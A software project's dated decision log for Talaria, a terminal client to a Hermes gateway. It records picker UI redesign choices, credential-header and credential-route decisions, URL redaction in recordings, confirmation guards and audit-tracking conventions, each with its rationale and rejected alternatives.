**Revisit when.** Anyone runs Talaria against a desktop-spawned gateway — that
single run settles it either way. Also revisit if Hermes moves the terminal
buffer out of the desktop renderer, which would remove the environment gate
along with the reason for this entry.

### The picker is a modal dialog, overturning KTD3 — a listing is read, a picker is operated

**Author.** the picker redesign, on the operator's verdict at first live use

**Decision.** `/models` and `/profiles` open a modal dialog
(`talaria/ui/dialog.py`): arrows move a highlight, `enter` selects, typing
filters, `escape` backs out. KTD3 of the 2026-08-06 plan — a foldable region
with no focus and no keys, selected by typing `/models <n>` — is **overturned**.
The foldable `PickerRegion` is removed rather than kept alongside; both prior
arts have exactly one surface, and two surfaces showing the same list is worse
than either.

**Why the original decision was wrong, stated precisely, because it was not
careless.** KTD3 reasoned from `talaria/ui/palette.py:1-22`, which rejected a
modal search box for the *command listing* on the grounds that it would put a
second focus owner in front of the composer. That reasoning is correct and it
still stands for the palette. What it missed is that a command listing is
something an operator **reads** and a picker is something an operator
**operates**, and operating needs keys. The specific collision KTD3 was dodging
is real: the composer owns `enter` as "send message" while a picker needs
`enter` as "select the highlighted row". KTD3 avoided it by taking no focus at
all, and the numbered list was the price of that dodge. A modal does not dodge
it — while the dialog is up it is the only focus owner, so `enter` is
unambiguous, and on close the caret returns to the composer under the existing
rule in `talaria/ui/focus.py`. The operator's words, recorded in `QUEUED.md`:
"I expected it to work like the Hermes TUI. `/models` would open up a dialog
picker of some sort, not just a list I now need to pick a number."

**Prior art, read at pins, in ADR-0003's sense — behaviour to learn from, not a
source tree to translate.** Qwen Code v0.21.5
(`packages/cli/src/ui/hooks/useSelectionList.ts`) keeps its selection state in a
pure reducer with the rendering separate, which is why
`talaria/domain/selection.py` is a pure model this widget merely draws — and why
every navigation, filter and restock rule is tested with no terminal at all.
Hermes `ui-tui/src/components/modelPicker.tsx` at `f1470ec76` supplies the
staged shape (a provider, then that provider's models), type-to-filter, the
centred scrolling window, and the layered `escape` that clears a filter before
it pops a stage.

**Two places the prior art was deliberately not followed.**

- *Navigation visits unselectable rows rather than skipping them.* Qwen Code's
  `findNextValidIndex` steps over disabled entries, which is right for a
  five-row menu seen whole. Talaria's model list is about a hundred rows behind
  a window, and a provider is unauthenticated for a reason the operator can act
  on — skipping would make those rows unreachable *and* unexplained. The
  highlight lands, and `enter` names the reason it refuses.
- *Movement is arrows and the page, home, and end family only.* Emacs-style `ctrl+p`
  is taken by Textual's own command palette (`App.COMMAND_PALETTE_BINDING`) and
  opens over the dialog; vim-style `j`/`k` are printable and belong to the
  filter, which is the wall Qwen Code's `disableVimNav` flag exists for. Both
  are asserted in `tests/ui/test_dialog.py` so neither is re-tried from memory.

**What did not change, and it is the reason the blast radius is small.** The
dialog emits the same 1-based row number `/models <n>` has always taken, and the
app dispatches it through the identical `select_model` / `select_profile` path.
Every refusal on that path — stale connection epoch (KTD4), unauthenticated
provider, undialable profile, already-connected profile — is unchanged and
untouched, so the surface that carried the row-19 live acceptance evidence is
the surface still doing the work.

**Rejected: a navigable region with `enter` conditional on an empty composer.**
The other shape put to the operator. It keeps KTD3 and needs no focus owner, and
it was rejected because "`enter` means two different things depending on
whether the composer happens to be empty" is a rule the operator has to learn
and cannot see. The operator chose the modal.

**Revisit when.** Textual's command palette is disabled or rebound, which frees
`ctrl+p` and makes emacs-style movement available; or a third surface wants the
same list-and-select shape, at which point `PickerDialog` is the widget and the
`PickerSource` protocol is the seam to build against.

### The picker shows two kinds of "current model" and names them apart, rather than picking one

**Author.** the operator's first round of feedback on the modal picker

**Decision.** The model picker marks and opens on the model **this session is
using**, tracked by Talaria itself (`SessionModel` in `talaria/ui/picker.py`),
and separately annotates the model the gateway reports as the **profile's
default**. Both rows render with their own note; only the session's row takes
the marker and the opening highlight. `SelectableRow.is_current` is renamed
`is_profile_default`, which is what it always held.

**Why two.** They are two different facts and Hermes keeps them in two
different places. `slash.exec` with `/model <name> --provider <slug>` changes
the running session and says so; `GET /api/model/options` builds its `model`
field from `load_config()` — the profile's `config.yaml` — so it answers for
the *next* session and never changes in response to a switch. Showing one and
calling it "current" made the picker mark a row the operator had just moved
away from. Showing one and suppressing the other would have left them unable to
see why Talaria disagrees with the Hermes dashboard. The mechanism is written
up in `LEARNINGS.md` under the same date.

**The honesty clause on the tracked value.** The switch is recorded only when
`RpcOutcome.confirmed` — a reply the gateway actually sent. An `unknown`
outcome means the call went out and nothing came back, and marking the row
there would put a claim on screen that Talaria cannot support. The record also
carries the session id it was made on and is checked against the focused
session at every read, so a resume or a profile switch cannot inherit it.

**Rejected: refetch the catalogue when the picker opens.** The obvious fix, and
it fixes nothing — the store it reads is not the store the switch writes, so
the refetched answer is identical. It would have cost a round trip per open and
added a failure path, in exchange for the same wrong marker.

**Revisit when.** Hermes publishes a session's own model over the transport —
an RPC, or a field on a session frame. That is a better source than Talaria's
memory of what it sent, and it would also answer for switches made from outside
Talaria, which nothing here can see.

### Left and right arrows are second names for back and select

**Author.** the operator's first round of feedback on the modal picker

**Decision.** In `PickerDialog`, `right` does exactly what `enter` does and
`left` does exactly what `escape` does — including `right` dismissing on a
final row and `left` closing the dialog at the root. Not a subset: `left` is
the same layered back, clearing a filter before it pops a stage.

**Why both rather than a choice.** The two-level shape (a provider, then that
provider's models) is spatial, and horizontal arrows are what a hand reaches
for in a spatial list. `enter`/`escape` stay because they are what the prior
art uses and what the hint has always named. The hint now names both pairs;
an affordance an operator has to discover by trying is one they will not find.

**What makes them free to take.** The filter is append-and-backspace with no
caret in it, so nothing else wants those keys. If the filter ever grows cursor
movement, `left`/`right` are the first two keys that collide — the note is in
`PickerDialog.on_key`'s docstring, where somebody adding that will be reading.

## 2026-08-06

### The admin HTTP credential rides two headers: `Authorization: Bearer` as decided, plus Hermes's dedicated session header

**Author.** building the admin HTTP client and its pure decode (unit U1 of `docs/plans/2026-08-06-model-picker-and-v0-1-closure-plan.md`)

**Decision.** KTD2 of that plan — "the credential rides an `Authorization: Bearer` header on HTTP" — is **confirmed, not revised**. The plan named one contingency that would have overturned it (source showing a query parameter is the supported HTTP form); that contingency did not fire. `talaria/transport/admin.py` additionally sends the same value in `X-Hermes-Session-Token`, which is a refinement of the decision rather than a departure from it.

This closes the item the entry below leaves under **"Deliberately left open."**

**The citation.** At Hermes `863e31318`, `hermes_cli/web_server.py`'s `_has_valid_session_token` accepts exactly two header forms and its own docstring ranks them: "The dedicated session header avoids collisions with reverse proxies that already use `Authorization` (for example Caddy `basic_auth`). We still accept the legacy Bearer path for backward compatibility with older dashboard bundles." The check is an `or`, so either header alone authenticates.

**Why the query-parameter form is not available here, stated so nobody re-tries it.** The WebSocket credential is a query parameter because Hermes reads `ws.query_params` only — the fact `talaria/transport/credentials.py` pins. The HTTP reader is different code: `_QUERY_TOKEN_API_PATHS` in the same module is a frozenset of exactly one path, `/api/files/download`, and `_has_valid_query_token` returns `False` for everything else. Confirmed live: `GET /api/model/options?token=<token>` answers **401**.

**Why both headers rather than either alone.** Bearer alone is the version-compatible choice — Hermes documents it as the form older bundles use, and ADR-0001 makes Talaria a client of a gateway it did not launch, so version skew is a real condition rather than a hypothetical. The dedicated header alone is the correct choice behind a reverse proxy that consumes `Authorization`, which is the exact collision Hermes names. Sending both is right in both directions. The cost is that the credential now has two header names, which is why `CREDENTIAL_HEADERS` is a named constant the leak tests iterate rather than two literals at the call site — a third form cannot be added without the absence assertions following it.

**Rejected: the dedicated header alone.** Cleaner, and it is the form Hermes prefers. Rejected because the installed checkout is shallow (one commit), so nothing available locally can date when that header was introduced — choosing it alone would have been a bet on gateway versions with no evidence behind it.

**A second finding, recorded because it will look like a bug later.** `GET /api/model/info` is in `hermes_cli/dashboard_auth/public_paths.py`'s `PUBLIC_API_PATHS` and needs **no** credential (confirmed live: no credential → 200), while `GET /api/model/options` is gated (no credential → 401). Talaria authenticates both uniformly anyway: the allowlist is Hermes's to revisit, and a client that only authenticated the endpoints currently requiring it would break silently on the release that gates one more.

**Revisit when.** Hermes drops the legacy Bearer path — its docstring already calls it legacy, so this is a question of when and not whether. At that point the Bearer header becomes dead weight and should be removed in the same change that raises Talaria's minimum supported gateway. Also revisit if Talaria ever needs a *gated* (OAuth) dashboard, where neither header applies and the SPA authenticates by cookie.

### The model picker reads the gateway's HTTP API, folds like the command listing, and switches profiles by reconnecting

**Author.** planning the model picker and the closure of v0.1 (`docs/plans/2026-08-06-model-picker-and-v0-1-closure-plan.md`)

**Decision.** Model and profile discovery goes over the transport, against the HTTP API Hermes serves on the same origin as the gateway WebSocket (`GET /api/model/options`, `GET /api/profiles`), reusing the origin derivation `talaria/transport/refresh.py` already established. The picker is a foldable region in the existing layout, not a modal overlay. Switching profiles means dialing a different gateway, not asking the running one to change.

**Why not read Hermes's own cache file.** `~/.hermes/provider_models_cache.json` holds exactly the list a picker wants, and reading it would be one line. ADR-0001 makes Talaria a client that dials a gateway **it did not launch**, potentially on another host — so a local file read does not fail when the gateway is remote, it silently returns *this* machine's model list for *that* machine's gateway. A wrong answer that looks like a right one is the failure mode this repository keeps paying for.

**Why a foldable region rather than an overlay.** `talaria/ui/palette.py:1-22` already rejected a modal search box for the command listing, on the grounds that it "would put a second focus owner in front of the composer, which is the one widget the interface is built around." The picker faces the identical tradeoff. Taking the opposite answer for the same tradeoff, in the same interface, would leave two contradictory precedents and no recorded reason — so the picker follows the standing decision, and reopening it stays available as its own change with its own argument.

**Why switching profiles is a reconnect.** `POST /api/profiles/active` sets a sticky preference for subsequent CLI commands and gateways and, in its own words, "does not retarget the already-running dashboard process" (`hermes_cli/web_routers/profiles.py:489`). A profile is a separate Hermes home with its own gateway, so `GET /api/profiles` is an endpoint directory — its `gateway_running` field says which entries are dialable — and Talaria never calls the POST. This also means each endpoint has its own credential, since every dashboard mints its own; the provider already resolves per dial, so the switch re-resolves rather than carrying one across.

**Deliberately left open.** Which credential form the HTTP surface officially uses. The WebSocket credential is a query parameter because Hermes reads `ws.query_params` only, a fact `talaria/transport/credentials.py` pins to source. An `Authorization: Bearer` header was observed working over HTTP on 2026-08-06, but observing a form work is not the same as establishing it is the supported one — the plan's first unit reads the Hermes source and cites it before any code depends on the answer.

**Revisit when.** The gateway grows a JSON-RPC method advertising models, which would make the HTTP surface unnecessary; or a second region wants the same list-and-select shape, at which point the picker's region is a widget rather than a feature.

### A document that gates a decision declares its blocking conditions in a form a test can read, and the test — not a convention — is what closes the loop

**Author.** closing the deferred item DRIFT-04 left behind: "A gating document has no inbound link from the work that clears it, so nothing re-opens it when it goes stale"

**Decision.** A document whose verdict gates a release, a merge, or a go/no-go call carries a fenced `gate` block stating its identifier, the verdict it currently holds, a `review-by` date, and one `blocks-on` line per condition holding that verdict in place, each naming an evidence-table row. `tests/docs/test_gating_documents.py` reads that block against the document's own prose. Work elsewhere that clears a condition records it as `Clears: <gate-id>#<condition-id>`. The first gate is the v0.1 daily-driver verdict, `v0-1-daily-driver`.

**Why a test and not a convention, when the deferred item proposed a convention.** DRIFT-04 did not happen because somebody forgot to write a backlink. It happened because the author of the clearing work had no reason to think about the verdict at all, and nothing in the repository could see that `LEARNINGS.md` and the verdict now asserted opposite things. A convention that depends on remembering is the mechanism that already failed, written down — so the deferred item's own first option was rejected as the fix and kept only as the notation the check reads.

**What makes the loop close without anybody remembering.** Editing the evidence-table row is what an author naturally does when a condition clears. One test then requires the gate block to quote the row's grade correctly, so the block cannot stay behind; a second refuses a block that still blocks on a condition the table now grades settled. Following the natural edit therefore forces the verdict to be restated. Both directions are pinned: flipping row 6's grade with the block left alone fails the first test and nothing else, and flipping both fails the second and nothing else.

**Why `review-by` exists even though it makes a test fail on the calendar.** Every other check needs somebody to edit something. A gating document that simply sits while the evidence moves — exactly what happened for three days — trips none of them. The horizon is the one assertion that fires on its own, and the cost is a red build on a day nobody changed code, landing on whoever is passing. That cost was weighed and accepted: moving the date is a visible act in a diff that a reviewer can question, and silence was not.

**Rejected alternative — the backlink convention alone.** Precise, cheap, and it fires only if the person who has already failed to think about the gating document remembers to write a line about it. Kept as the notation, rejected as the mechanism.

**Rejected alternative — a periodic re-read sweep.** It works: an audit found DRIFT-04. It cost a forty-requirement sweep to catch one stale paragraph, and it is late by up to one interval. `review-by` is that shape reduced to a single assertion, which is the affordable part of it.

**Rejected alternative — fire whenever the journal gains an entry since the gate was last reconciled.** Event-driven rather than calendar-driven, which is the better trigger in principle: it fires because work happened. Rejected on noise. `LEARNINGS.md` gains entries constantly, so it would fire almost every commit and be bumped without a re-read — a check that is always rubber-stamped is worse than no check, because the bump looks like reconciliation in the history.

**Rejected alternative — parse the conditions out of the prose and skip the block.** No parser can read "row 19 stays unmet, on a narrower reason than it used to carry" reliably, and one that half-works fails open. The block is redundant with the prose on purpose, and the redundancy is what is being checked.

**Revisit when.** A second gating document is written, which is the first real test of whether the block generalizes past an evidence-table-shaped document; or the horizon fires twice in a row and is bumped both times without anything moving, which would mean it is measuring the calendar rather than staleness.

### `HERMES_DASHBOARD_SESSION_TOKEN` leaves the credential chain, and row 13 may be re-graded exactly one step — not to *met*

**Author.** unit U3 of `docs/plans/2026-08-06-model-picker-and-v0-1-closure-plan.md`, executing KTD8 — option (b) of `QUEUED.md`'s entry "R1's environment clause is unmet, and no change to Talaria can meet it"

**Decision.** Talaria no longer reads a credential from `HERMES_DASHBOARD_SESSION_TOKEN`. The constant that named it (`TOKEN_ENV_VAR`) and the `_resolve` branch that read it are deleted from `talaria/transport/credentials.py`, and `"environment"` is removed from the `CredentialSource` type. Three routes remain, highest precedence first: a `token` query parameter on `TALARIA_GATEWAY_URL`; a `token` key in `<config_dir>/credentials` at mode `0600` or stricter, which `talaria refresh-credential` writes; and the interactive hidden prompt. Both refusal messages in `credentials.py` and the `talaria record` refusal in `talaria/cli.py` were rewritten to name only those three. `README.md` carries the decision and the caveat below.

#### How far this lets the v0.1 daily-driver verdict's row 13 be re-graded — the whole point of writing this down

U7 owns the verdict document and grades row 13 against this section; U3 deliberately does not touch it. What (b) supports, and nothing beyond it:

**Supported — the true claim, stated narrowly.** No credential route Talaria supports *requires* a credential in the process environment, and the operator who unsets `HERMES_DASHBOARD_SESSION_TOKEN` loses nothing: the credential file is a complete, first-class route with no environment footprint at all, and `talaria refresh-credential` removes the setup cost that was the original argument for the variable. R1's environment clause is therefore **satisfiable by operator procedure** rather than impossible, which it was not before.

**Not supported — do not write this anywhere.** That R1's environment clause is now met, technically or otherwise. An inherited variable stays visible in `/proc/<pid>/environ` for the life of the process; the kernel snapshots the environment block at `exec` and no code change touches that snapshot. Talaria not *reading* a variable does not make it unreadable to anyone else. `tests/transport/test_process_surface.py::test_the_inherited_credential_is_visible_in_the_process_environment` still asserts that failure, unchanged, and is meant to go red only if some future Talaria genuinely scrubs its inherited environment — at which point someone deletes it on purpose.

**Also not supported, and this one is easy to overclaim.** That no supported route puts a credential in the environment. Route 1 — a `token` on `TALARIA_GATEWAY_URL` — is an environment variable carrying a credential, and KTD8 explicitly keeps it. So the sentence "the environment is no longer a credential source" is false as written; the accurate sentence is "the environment is no longer a *required* credential source, and the dedicated credential variable is gone." Row 13 may be re-graded to reflect that a documented, measured, environment-free route exists and is the recommended one. It may not be graded *met*, and it may not be graded on the strength of a claim that Talaria reads nothing from the environment.

**Rejected alternative — option (a), keep the variable with a documented caveat.** `QUEUED.md` sized it Small against (b)'s Medium and it was the standing default. Rejected by the operator on 2026-08-06 because a caveat leaves the highest-precedence route being the one that cannot satisfy the requirement, so the safe path is the one the operator has to know to opt into. The recurring-setup objection that made (a) attractive was removed on 2026-08-04 by `talaria refresh-credential`.

**Rejected alternative — remove route 1 as well, so no environment-borne route survives.** This is the only change that would make "no supported route puts a credential in the environment" true, and it is tempting for exactly that reason. Rejected as out of scope: KTD8 names the three surviving routes explicitly and route 1 is one of them, and `talaria record`'s design leans on `TALARIA_GATEWAY_URL` resolving both halves.

> **Overturned 2026-08-07, one day later, and the rejection's second premise was false when written.** `talaria record` does not lean on that variable: measured under `env -i`, it authenticates against a live gateway and records from the `0600` credential file alone, whose `url` key already supplied the endpoint half. Route 1 is gone; see "The endpoint URL stops being a credential source, and the decision that kept it is reopened because both its premises measured false" under 2026-08-07. This paragraph is left standing rather than edited, because what it got wrong — asserting a dependency without running the two-command check that would have refuted it — is the more useful record.

**Rejected alternative — keep `TOKEN_ENV_VAR` and `"environment"` as public names.** The plan permitted keeping the constant if anything still needed it; nothing in production did. A source label nothing can produce is a precedence chain a test can still claim to have observed, and it is the seam a reintroduction slips back through. Deleting both cost seven test files a one-line change and made `mypy --strict` the thing that catches a stale label at merge — the cheapest possible place for that failure to land.

**Cost, stated plainly.** Every operator whose shell exports the dashboard variable and nothing else must run `talaria refresh-credential` once, or put a `token` on `TALARIA_GATEWAY_URL`. Eight test modules changed. Two rotation tests that proved KTD11's "a rotated credential is picked up without a restart" through the environment variable were re-expressed against the credential file and the endpoint URL rather than deleted — deleting a rotation test along with its variable would have taken a live guarantee with it and left no red anywhere.

**Revisit when.** Hermes gains an HTTP or file-based way to hand a client its session token directly, which would make the endpoint-URL route unnecessary and let route 1 go too — the one change that would let row 13 move again; or a gated (non-loopback) deployment arrives and `GatedTicketProvider` rewrites the chain wholesale.

> **The first condition was already satisfied when this was written, by two days.** `talaria refresh-credential` shipped 2026-08-04 and does exactly what the condition describes: it fetches the dashboard index over HTTP, unauthenticated, and reads the injected session token out of the page. Nobody checked, so a condition that was already true read as a thing to wait for. Fired 2026-08-07, and route 1 went with it.

### The default-model write extends `/models`'s own grammar; it does not add a fourth local command, and the profile it writes is the connected one, not a typed one

**Author.** v0.1 model-picker plan, unit U5 (`POST /api/model/set`)

**Decision.** `/models <n> default` writes catalogue row `<n>` as the default model for `self.current_profile` — the profile this session is already connected to (U4) — and `/models <n> default confirm` is the second act KTD7's expensive-model guard requires when the first comes back `confirm_required`. Neither is a new `LocalCommand`; both are argument shapes `_perform_models` parses off the existing `/models` entry, matching the plan's own design note that "U5 adds no command; setting a default is an act inside the picker." The profile the write targets is never typed on the command line — a session with no connected profile (`current_profile == ""`) refuses the write with `MODEL_DEFAULT_NO_PROFILE` rather than asking which profile was meant.

**Evidence.** Hermes's `POST /api/model/set?profile=<name>` accepts any profile name in the query string, including one the connected dashboard is not itself running (`_apply_model_assignment_sync` opens `_profile_scope(profile)` around the write) — so *architecturally* Talaria could let an operator type an arbitrary profile name. It does not, because U4 already gives the operator a way to name a profile: switch to it. A second way to name one on this command line would be two spellings of the same fact that can silently disagree.

**Rejected alternatives.** *A fourth `LocalCommand`, `/model-default` or similar* — the plan's summary explicitly rules this out, and a fourth plural/singular-shadowing name is one more collision an operator has to learn (`/models` vs. Hermes's `/model` is already one). *Accept a profile name as a third argument, `/models <n> default <profile>`* — lets a mistyped profile name write a default to a profile the operator did not mean to touch, silently, with no dial and no confirmation of *which* profile beyond the string typed; scoping to the connected profile makes "which profile" a fact the operator already established by connecting to it.

**Cost.** An operator who wants to set a default for a profile other than the one they are on must switch to it first (`/profiles <n>`), then write the default. Two acts instead of one, but each is legible on its own and neither can target the wrong profile by typo.

**Revisit when.** The picker's profile mode grows a per-row "set as default without switching" act — at which point the profile becomes an explicit selection from the profile listing rather than an implicit one from `current_profile`, and the two mechanisms should be reconciled rather than left to diverge.

### KTD7's two-act confirmation is enforced by call shape at every layer, not by trusting a caller to remember

**Author.** v0.1 model-picker plan, unit U5, implementing KTD7 ("the expensive-model confirmation is surfaced, never auto-confirmed")

**Decision.** `confirm_expensive_model` has no default anywhere it is threaded through: `AdminClient.set_default_model` declares it a required keyword, and `TalariaApp.set_model_default` takes `confirm: bool = False` but the *only* call site that ever passes `confirm=True` is the branch of `_perform_models` that matched the literal second word `confirm` in `/models <n> default confirm`. A bare `/models <n> default`, typed any number of times, always resolves to `confirm=False` — repeating it is not the second act, because nothing about repeating the same line changes what is passed.

**Evidence.** `tests/transport/test_admin.py::test_set_default_model_has_no_default_for_confirm_expensive_model` asserts the transport-level guarantee via `inspect.signature`. `tests/ui/test_picker.py::test_confirm_required_shows_the_message_and_the_first_call_never_confirms` and `test_the_second_distinct_act_resends_confirmed_and_completes` assert the UI-level guarantee behaviourally: two separate `pilot.press("enter")` submissions, the first of which the double records with `confirm_expensive_model: False` regardless of how many times it is sent.

**Rejected alternatives.** *A confirmation flag on the picker widget's own state, toggled by a keypress* — would satisfy KTD3's "no captured caret" rule poorly, since a stateful toggle the operator cannot see the value of is exactly the kind of hidden mode KTD3's "selection by command" was chosen to avoid. *Auto-resend with `confirm_expensive_model=True` after showing the message once* — is the literal failure KTD7 exists to prevent: the entire feature's motivation is not spending money by accident, and an automatic second call defeats the one guard already protecting against that.

**Cost.** An operator who intends to accept an expensive-model default must type two lines instead of one. That friction is the point, not a side effect.

**Revisit when.** Hermes's cost guard grows a per-session "always confirm for me" preference that this plan did not anticipate — at which point the guard, not Talaria, would be deciding whether a second act is required, and this decision would need to say how Talaria surfaces that preference rather than assume the guard always fires.

## 2026-08-05

### When the deliverable is evidence rather than code, a reproducible measurement stands in for a test gate — and the measuring script stays out of the repository

**Author.** planning the restatement of the v0.1 daily-driver verdict (DRIFT-04), where the only code change is one docstring

**Decision.** Work whose product is a graded claim — an audit row, a verdict, a requirement marked met — is gated by a **measurement anyone can re-run**, not by the suite. The document states the method precisely enough that a reader holding a corpus reproduces the number, and the number written into the document is the one the measurement printed. The script that produced it is **not** committed.

**Why not commit the script.** It can only run on a machine holding recordings, and R29 keeps corpora out of version control permanently. A committed grader would therefore be a check that never executes in CI and sits skipped on every machine that matters — worse than no check, because a permanently-skipped test reads as coverage. Describing the method in the artifact costs a reader more effort and cannot rot into a false green.

**Why a stated method rather than a stated number.** A number with no method behind it is exactly what DRIFT-04 is: the verdict's R2 and R3 rows carried confident reasons that nobody could re-derive, so nothing caught them when they stopped being true. A method survives the corpus growing; a number does not.

**The control that makes it a measurement and not an agreement.** A re-grading pass that confirms everything it examined has not measured anything. At least one claim must come back **false** — for this work, row 6 of the verdict, which planning measured and found unchanged: exactly three of the thirteen evidence-only gateway methods have live evidence and ten still have none, unchanged since 2026-08-02 despite a client that has since attached repeatedly. A pass reporting universal improvement is re-run rather than believed.

**Rejected alternative — commit the grader with a skip-if-no-corpus guard.** It buys a green tick that measures nothing wherever it runs, and it puts the thing that decides whether a release gate opens behind a check that is structurally incapable of failing in CI.

**Rejected alternative — treat the project check as the gate.** `ruff`/`mypy`/`pytest`/`bandit` running green says nothing about whether a verdict row is true. Using it as the gate here would be the same category error as an exit-code assertion that more than one route can satisfy (see the 2026-08-05 LEARNINGS entry on vacuous refusal tests).

**Revisit when.** A second artifact needs the same treatment. One instance is a decision; two make it a convention worth a shared helper, and at that point the "do not commit the script" call is worth re-testing against whatever the second case needs.

### A corpus citation names its scope in its label, because "the corpus" is not one thing

**Author.** restating the v0.1 daily-driver verdict (DRIFT-04), KTD4 of the restatement plan

**Decision.** A citation of recorded evidence states which of two different constructions produced it, and the label carries that distinction rather than leaving it to be inferred:

- **One recording.** `live_corpus_identity` (`talaria/replay/gate.py:317-328`), the repository's existing helper: `sha256` over one file's raw bytes, labelled `talaria-live-v1-<frames>f-<sha256[:12]>`. Both citations already in the repository before this restatement are this form — `talaria-live-v1-32f-5f477fa24fa5` (the 32-frame recording behind R3's replay comparison) and `talaria-live-v1-5773f-88a3604c34b7` (the Textual gate results).
- **The whole corpus.** An aggregate this helper cannot produce and whose label must not borrow the single-recording form: `talaria-live-corpus-v1-<total frames>f-<sha256[:12]>`, hashing each recording's raw bytes concatenated in filename-sorted order, with the frame count summed across the corpus. `talaria-live-corpus-v1-2659f-bd69e537f1d9` is the first use, behind the verdict's restated row 6 and row 2.

**Why the label has to carry the distinction rather than the surrounding prose.** A reader who reaches for `live_corpus_identity` to check an aggregate figure gets a different hash back — not because the number is wrong, but because the label gave no signal that a different construction produced it. That is exactly the failure KTD1 names: a number nobody can re-derive is not evidence. The `-corpus-` segment is what lets a reader tell, from the label alone and before recomputing anything, which construction to reproduce.

**Rejected alternative.** Reuse `live_corpus_identity`'s label form for the aggregate and rely on the citing sentence to say "aggregate" in prose. Rejected because a label is copied and pasted more often than the sentence around it is read; the distinction has to survive that.

**Revisit when.** A third construction is needed — a windowed or filtered subset of the corpus, say — at which point this becomes a small family of scoped label prefixes rather than two, and the naming rule should be written once rather than per-construction.

### A URL fragment is withheld whole in a recording and dropped outright from a dialled endpoint

**Author.** closing the P2 left open by the code-review gate on the credential-and-bridge-drift remediation

**Decision.** A URL can carry a credential in three positions, and the frame log now withholds all three: a credential-shaped query parameter, the userinfo ahead of the host, and the fragment. The fragment is taken **whole and unread** — every fragment, not only ones that look credential-bearing. The two code paths treat it differently on purpose:

| path | function | treatment | why |
| --- | --- | --- | --- |
| the URL that is *recorded* | `redact_url` | replaced by `%5Bredacted%5D` | a reader must see a marked hole, not a URL that looks like it never had a fragment |
| the URL that is *dialled* | `strip_credential_query` | removed | this URL is used, not read; a marker on it would be junk sent to a gateway |

**Why withhold the whole component instead of filtering inside it.** A fragment is one opaque string. `#token=v` and `#v` are equally ordinary ways to write one, so there is no key to match against `CREDENTIAL_QUERY_KEYS` and no structure to filter. That leaves only "take every fragment" or "take none", and none was the state this replaced. It is the same reasoning that already takes the whole userinfo rather than the half after the colon: guessing which part of an opaque component is the secret leaks exactly the case worth catching.

**The cost, accepted knowingly.** This is the widest of the redactor's five deliberate divergences from the TypeScript reference, and the only one that fires on a value plainly holding no credential — a document anchor on an unrelated `https` URL quoted inside a frame body is now withheld. Over-redaction is a real failure here, not the safe direction; the corpus exists to be studied. It is accepted because the loss is one anchor, it is recorded as a `url-credential` redaction rather than applied silently, and Talaria's own `ws`/`wss` endpoints lose nothing at all: a fragment is a client-side selector that is never sent on the wire.

**Why this was a format decision and not a bug fix.** `endpoint` is a documented field of a format other tools read, so widening what it withholds changes a promise rather than correcting a mistake. `docs/formats/frame-log.md` now states the promise and the date it changed, because a recording made before 2026-08-05 may carry a fragment verbatim and a reader has no other way to know.

**Rejected alternative — parse the fragment as a query string and redact credential-shaped keys.** It preserves the most information and is wrong: a fragment has no defined syntax, so `#section-token-handling` parses as a key and `#eyJhbGci…` parses as one too. The rule would be a guess dressed as a filter, and its failures would be silent.

**Rejected alternative — drop the fragment in the recorder as well, for one rule everywhere.** Simpler to describe, but it makes the two cases indistinguishable on disk: a URL that never had a fragment and a URL whose fragment was removed would read identically. This module's standing rule is that withholding is recorded rather than silent.

**Revisit when.** The path becomes coverable. The path is the one remaining position a credential can ride in — the `ws://host:9222/devtools/browser/<GUID>` shape Chrome hands out is a live example — and it is left uncovered because every available rule over-redacts worse than it protects. That was also described as blocked on the KTD6 comparator, which could express an authorized divergence in query keys but not elsewhere; this change widened the comparator by exactly the move a path rule would need, so the comparator is no longer the obstacle and only the over-redaction question is.

### An audit's findings graduate to a dated register in `docs/analysis/`, and every open one is mirrored into `QUEUED.md`

**Author.** post-v0.1, conformance audit, at the point the last in-scope finding was remediated

**Decision.** A finding register lives at `docs/analysis/<date>-<audit>-findings.md` and holds every finding the audit produced — resolved ones included, with the commit or pull request that closed them. Any finding still open is *also* written as a `QUEUED.md` entry that names the register as its source. The register is the narrative and the evidence; `QUEUED.md` is the worklist. Neither is a substitute for the other.

**Why the register, rather than only `QUEUED.md` entries.** A finding carries three things the worklist has no place for: how it was found, why the records that should have caught it did not, and what its existence says about the method that produced it. The R1 grading disagreement is the example — the reading pass produced a confident wrong grade sourced from a false sentence in this project's own journal, and that result is the audit's most useful output. It is not deferred work, so it would have no home in `QUEUED.md` and would be lost.

**Why also mirror into `QUEUED.md`, rather than only the register.** Nobody consults a dated analysis document at the moment they need it. DRIFT-02 is the proof: its whole defect was that removing the TypeScript tree under `src/` would silently retire R28's proof, and its resolution is a record placed where the person doing the removal will actually hit it. A register entry alone would have reproduced the original failure in a new location.

**Why an audit's working notes stay out of the repository until the remediation decision is made.** Partial grades read exactly like findings. While grading is in progress the list lives in session scratch, and it graduates once the decision about what to fix has been taken — which is what happened here.

**Rejected alternative — file each finding as a GitHub issue and keep no register.** Issues are good at assignment and bad at standing evidence: they close, they are not read in the tree, and a reader auditing the auditor cannot diff them against the code at a commit. The two are not exclusive, but the tree is the authority.

**Rejected alternative — fold everything into `LEARNINGS.md`.** That file records what was learned from work that was done. Most of an audit's value is findings *not yet* acted on, which is a different lifecycle and would swamp it.

**Revisit when.** A second audit runs. Two dated registers with overlapping requirement coverage will need a rule for which one is current — most likely that the newer supersedes the older per requirement, stated in the newer — and that rule does not exist yet because there has only ever been one.

## 2026-08-04

### Every gateway method Talaria names must be pinned in the compatibility baseline, and a scan enforces it

**Author.** post-v0.1, conformance audit, first pass

**Decision.** `tests/domain/test_compat_coverage.py` parses `talaria/` for module-level `*_METHOD` string constants, and `talaria/ui/prompts.py` for the `_BRIDGES` table, and requires every method name it finds to be in `REQUIRED_METHODS`. The check is deliberately one-directional: the baseline may hold methods that no constant names, because the read-only probes are issued by iterating `COMPAT_BASELINE` itself and so need no constant.

**Why.** `slash.exec` was dispatched by `talaria/domain/commands.py` and absent from the baseline, which made it invisible to the startup check R34 relies on — see the LEARNINGS entry of the same date. Size assertions already existed (`len(EXPECTED_PROBE_SET) == 5`, `len(FORBIDDEN_AT_STARTUP) == 12`) and both passed throughout, because a count pins the size of the list and says nothing about whether the list is the right one. The gap can only close from the other direction: start from what the code declares and require the baseline to account for it.

**Why parsing rather than importing.** Parsing reaches modules nothing in a domain test would otherwise import, cannot run whatever a module does at import time, and keeps the terminal framework out of `tests/domain/` — the bridge table lives in `talaria/ui/prompts.py`, which imports Textual at module scope. The cost is that the scan depends on a naming convention, which is why the falsifiability control pins the ten method names it is known to reach and the bridge table's exact five.

